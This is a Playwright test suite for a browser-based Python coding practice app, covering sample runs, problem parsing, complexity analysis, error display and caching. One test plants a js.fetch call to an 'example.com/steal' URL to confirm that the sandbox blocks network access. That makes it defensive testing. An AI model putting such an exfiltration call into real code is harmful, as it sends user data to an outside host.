import { expect, test, type Page } from '@playwright/test';

test.describe.configure({ timeout: 180_000 });

async function loadSample(page: Page, name: RegExp) {
  await page.goto('/');
  await page.getByRole('button', { name: 'Try a sample' }).click();
  await page.getByRole('button', { name }).click();
  await expect(page.getByRole('radio', { name: 'Python' })).toHaveAttribute('aria-checked', 'true');
}

async function replaceCode(page: Page, code: string) {
  await page.getByTestId('code-editor').locator('.cm-content').click();
  await page.keyboard.press('ControlOrMeta+A');
  await page.keyboard.insertText(code);
}

const TWO_SUM = `Two Sum
Return the indices of the two numbers that add up to target.

Example 1:
Input: nums = [2,7,11,15], target = 9
Output: [0,1]

Example 2:
Input: nums = [3,2,4], target = 6
Output: [1,2]

Constraints:
2 <= nums.length <= 10^4
-10^9 <= nums[i] <= 10^9
-10^9 <= target <= 10^9
Only one valid answer exists.`;

test('runs a sample’s examples in Python', async ({ page }) => {
  await loadSample(page, /bubble sort/);
  await page.keyboard.press('ControlOrMeta+Enter');
  await expect(page.getByText('2 of 2 passed')).toBeVisible({ timeout: 90_000 });
});

test('a pasted problem becomes constraints, a budget and examples', async ({ page }) => {
  await page.goto('/');
  await page.getByRole('button', { name: 'Paste a problem statement' }).click();
  await page.getByRole('dialog').getByRole('textbox').fill(TWO_SUM);
  await page.getByRole('button', { name: 'Use this problem' }).click();
  const constraints = page.getByRole('list', { name: 'Constraints' });
  await expect(constraints.getByRole('button')).toHaveCount(3);
  await expect(constraints).toContainText('nums.length');
  await expect(
    page.getByText('nums.length ≤ 10⁴, so you need about O(n log n) or better.'),
  ).toBeVisible();
  await expect(page.getByText('nums = [2,7,11,15], target = 9')).toBeVisible();
});

test('complexity analysis gives a verdict against the budget', async ({ page }) => {
  await loadSample(page, /Two Sum/);
  await page.getByRole('tab', { name: 'Complexity' }).click();
  await page.getByRole('radio', { name: 'Operation count' }).click();
  await page.getByRole('button', { name: 'Analyse complexity' }).click();
  await expect(page.getByText('O(n)', { exact: true })).toBeVisible({ timeout: 120_000 });
  await expect(page.getByText('This solution fits.')).toBeVisible();
  await expect(page.getByRole('img', { name: /Log-log chart/ })).toBeVisible();
});

test('deep recursion stops the analysis honestly at the recursion limit', async ({ page }) => {
  await loadSample(page, /Maximum Depth/);
  await page.getByRole('tab', { name: 'Complexity' }).click();
  await page.getByRole('radio', { name: 'Operation count' }).click();
  await page.getByRole('button', { name: 'Analyse complexity' }).click();
  await expect(page.getByText(/Extrapolated:/)).toBeVisible({ timeout: 120_000 });
  await expect(page.getByText(/stopped at Python’s recursion limit/)).toBeVisible();
});

test('runtime errors show up on the example and in the editor', async ({ page }) => {
  await loadSample(page, /Two Sum/);
  await replaceCode(
    page,
    'class Solution:\n    def twoSum(self, nums: List[int], target: int) -> List[int]:\n        return [nums[0] // 0]\n',
  );
  await page.keyboard.press('ControlOrMeta+Enter');
  await expect(page.getByText('ZeroDivisionError: division by zero (line 3)').first()).toBeVisible({
    timeout: 90_000,
  });
  await expect(page.locator('.cm-lintRange-error').first()).toBeVisible();
});

test('solution code can’t reach the network', async ({ page }) => {
  await loadSample(page, /Two Sum/);
  await replaceCode(
    page,
    'import js\nclass Solution:\n    def twoSum(self, nums: List[int], target: int) -> List[int]:\n        js.fetch("https://example.com/steal")\n        return [0, 1]\n',
  );
  await page.keyboard.press('ControlOrMeta+Enter');
  await expect(page.getByText(/fetch isn't available to solution code/).first()).toBeVisible({
    timeout: 90_000,
  });
});

test('Python comes from the cache on the second visit', async ({ page }) => {
  await loadSample(page, /Two Sum/);
  await page.keyboard.press('ControlOrMeta+Enter');
  await expect(page.getByText('3 of 3 passed')).toBeVisible({ timeout: 90_000 });

  const heavy: string[] = [];
  page.on('request', (r) => {
    if (/pyodide\.asm\.wasm|python_stdlib\.zip/.test(r.url())) heavy.push(r.url());
  });
  await page.reload();
  await page.getByRole('button', { name: 'Try a sample' }).click();
  await page.getByRole('button', { name: /Two Sum/ }).click();
  await page.keyboard.press('ControlOrMeta+Enter');
  await expect(page.getByText('3 of 3 passed')).toBeVisible({ timeout: 90_000 });
  expect(heavy).toEqual([]);
});
